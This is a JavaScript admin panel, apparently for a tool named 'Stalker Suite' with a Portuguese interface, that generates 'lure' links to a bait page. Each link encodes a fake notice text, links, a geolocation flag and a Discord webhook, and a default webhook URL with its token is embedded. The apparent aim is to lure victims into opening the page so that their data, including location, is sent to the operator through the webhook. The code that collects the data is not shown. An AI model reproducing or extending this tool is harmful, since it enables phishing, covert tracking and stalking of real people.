/* app.js — Painel Admin (Stalker Suite) */
(() => {
  'use strict';

  const $ = (id) => document.getElementById(id);
  const K_HOOK = 'stalker.hook';
  const K_LURES = 'stalker.lures';

  /* ===== webhook padrão (embutido) ===== */
  const DEFAULT_HOOK = 'https://discord.com/api/webhooks/1580672034327756922/Y12nwnPsTS8LviXBpUtKEpIqSHkeSBBZm0JgT26YjDRsbKHtoxjs2xTACOfyAkgpqpzb';

  /* ---------- utils ---------- */
  const b64u = (str) => {
    const bytes = new TextEncoder().encode(str);
    let bin = '';
    for (let i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
    return btoa(bin).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
  };

  const getHook = () => (localStorage.getItem(K_HOOK) || DEFAULT_HOOK).trim();
  const setHook = (v) => localStorage.setItem(K_HOOK, (v || DEFAULT_HOOK).trim());
  const getLures = () => { try { return JSON.parse(localStorage.getItem(K_LURES)) || []; } catch (e) { return []; } };
  const setLures = (v) => localStorage.setItem(K_LURES, JSON.stringify(v));

  function parseLinks(txt) {
    return txt.split('\n').map((l) => l.trim()).filter(Boolean).map((line) => {
      const i = line.indexOf('|');
      if (i < 0) return null;
      const label = line.slice(0, i).trim();
      let url = line.slice(i + 1).trim();
      if (!label || !url) return null;
      if (!/^https?:\/\//i.test(url)) url = 'https://' + url;
      return { label, url };
    }).filter(Boolean);
  }

  function collect() {
    return {
      slug: ($('slug').value.trim() || 'sem-slug').replace(/[^a-z0-9\-_]/gi, '-').toLowerCase(),
      t: $('title').value.trim() || 'Aviso Importante',
      m: $('message').value.trim(),
      c: $('cta').value.trim() || 'Continuar',
      l: parseLinks($('links').value),
      w: ($('webhook').value || getHook()).trim(),
      g: $('geo').checked
    };
  }

  function makeLink(slug, cfg) {
    const base = location.href.split(/[?#]/)[0];
    const url = new URL('view.html', base);
    url.searchParams.set('i', slug);
    url.searchParams.set('d', b64u(JSON.stringify({
      t: cfg.t, m: cfg.m, c: cfg.c, l: cfg.l, w: cfg.w, g: cfg.g
    })));
    return url.href;
  }

  async function copy(text) {
    try { await navigator.clipboard.writeText(text); return true; }
    catch (e) {
      const t = document.createElement('textarea');
      t.value = text; t.style.position = 'fixed'; t.style.opacity = '0';
      document.body.appendChild(t); t.select();
      let ok = false;
      try { ok = document.execCommand('copy'); } catch (_) {}
      t.remove();
      return ok;
    }
  }

  let current = '';

  function generate(show) {
    const cfg = collect();
    if (!cfg.w) $('whStatus').textContent = 'Sem webhook: a isca abre, mas não envia nada.';
    current = makeLink(cfg.slug, cfg);
    if (show !== false) {
      $('linkOut').value = current;
      $('openLink').href = current;
      $('out').hidden = false;
    }
    return current;
  }

  /* ---------- lista ---------- */
  function renderList() {
    const box = $('list');
    const items = getLures();
    box.innerHTML = '';
    if (!items.length) {
      box.innerHTML = '<li class="empty">Nenhuma isca salva ainda.</li>';
      return;
    }
    items.slice().reverse().forEach((item) => {
      const li = document.createElement('li');

      const meta = document.createElement('div');
      meta.className = 'meta';
      const b = document.createElement('b');
      b.textContent = item.t;
      const s = document.createElement('span');
      s.textContent = `/${item.slug} · ${new Date(item.ts).toLocaleString('pt-BR')}`;
      meta.append(b, s);

      const open = document.createElement('a');
      open.className = 'btn small ghost';
      open.textContent = 'Abrir';
      open.href = item.link;
      open.target = '_blank';
      open.rel = 'noopener';

      const cp = document.createElement('button');
      cp.className = 'btn small';
      cp.type = 'button';
      cp.textContent = 'Copiar';
      cp.onclick = async () => {
        cp.textContent = (await copy(item.link)) ? 'Copiado ✓' : 'Falhou';
        setTimeout(() => (cp.textContent = 'Copiar'), 1400);
      };

      const del = document.createElement('button');
      del.className = 'btn small danger';
      del.type = 'button';
      del.textContent = 'Excluir';
      del.onclick = () => {
        setLures(getLures().filter((x) => x.ts !== item.ts));
        renderList();
      };

      li.append(meta, open, cp, del);
      box.appendChild(li);
    });
  }

  /* ---------- eventos ---------- */
  $('webhook').value = getHook();
  $('whStatus').textContent = 'Webhook padrão carregado.';

  $('saveWebhook').onclick = () => {
    const v = $('webhook').value.trim();
    if (!/^https:\/\/discord(app)?\.com\/api\/webhooks\//.test(v)) {
      $('whStatus').textContent = 'URL inválida — esperado https://discord.com/api/webhooks/…';
      return;
    }
    setHook(v);
    $('webhook').value = getHook();
    $('whStatus').textContent = 'Webhook salvo ✓';
  };

  $('generate').onclick = () => generate(true);

  $('copy').onclick = async () => {
    if (!current) generate(false);
    const ok = await copy(current);
    $('copy').textContent = ok ? 'Copiado ✓' : 'Falhou';
    setTimeout(() => ($('copy').textContent = 'Copiar'), 1400);
  };

  $('saveLure').onclick = () => {
    const cfg = collect();
    const link = generate(true);
    const lures = getLures();
    lures.push({ slug: cfg.slug, t: cfg.t, ts: Date.now(), link });
    setLures(lures);
    renderList();
  };

  renderList();
})();
